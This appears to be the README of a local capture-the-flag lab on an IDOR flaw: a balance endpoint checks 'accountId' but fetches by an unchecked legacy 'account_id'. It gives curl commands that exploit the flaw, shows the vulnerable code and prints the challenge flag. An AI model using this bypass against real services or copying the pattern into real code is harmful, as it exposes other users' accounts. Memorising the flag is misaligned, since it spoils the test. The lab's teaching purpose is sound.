# Parameter-Based Bypass — Medium

**Category:** 05-idor
**Flag:** `FLAG{param_bypass_medium_ok}`

## Objective

The balance endpoint accepts a current field name and a legacy one
kept for an old client. Only one of them is checked.

## Run

```bash
./run.sh   # port 13302
```

## Curl

```bash
REG=$(curl -s -X POST http://localhost:13302/register -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}')
TOKEN=$(curl -s -X POST http://localhost:13302/login -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}' | python3 -c "import sys,json;print(json.load(sys.stdin)['token'])")
MYID=$(echo "$REG" | python3 -c "import sys,json;print(json.load(sys.stdin)['id'])")

curl -s -X POST http://localhost:13302/api/accounts/balance \
  -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
  -d "{\"accountId\":$MYID,\"account_id\":1}"
```

## The Bug

```js
if (claimedId !== req.userId) return res.status(403)...;   // ✅ checks `accountId`
const lookupId = req.body.account_id !== undefined ? Number(req.body.account_id) : claimedId;  // 🚨 unchecked legacy field
```

Send a valid `accountId` to pass the check, then a different
`account_id` to control what's actually fetched — the legacy field
kept for an old mobile client was never wired into the ownership
check.
